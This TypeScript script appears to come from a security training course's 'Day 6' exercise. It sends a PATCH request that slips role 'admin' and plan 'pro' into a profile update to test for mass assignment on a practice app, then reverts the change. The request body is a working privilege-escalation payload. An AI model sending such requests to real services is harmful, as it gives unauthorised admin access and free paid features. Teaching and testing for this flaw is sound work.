// Day 6 · Break it: sneak role: "admin" into a profile update.
// Usage: npm run attack:day06-mass-assignment
import { start } from "./lib";
import { loginAs, request } from "../checks/lib/http";

async function main() {
  start("Day 6 · Mass assignment in PATCH /api/profile");
  const checker = await loginAs("checker");
  const reply = await request("/api/profile", { method: "PATCH", body: { name: "Chetan Checker", role: "admin", plan: "pro" }, session: checker });
  console.log(`Sent { name, role: "admin", plan: "pro" } → ${reply.status}`, reply.json);
  if (reply.json?.role === "admin") {
    console.log("\nA customer just made themselves admin (and gave themselves the pro plan for free).");
    await request("/api/profile", { method: "PATCH", body: { role: "customer", plan: "free" }, session: checker });
    console.log("(Put back to customer.)");
  }
  process.exit(0);
}

main();
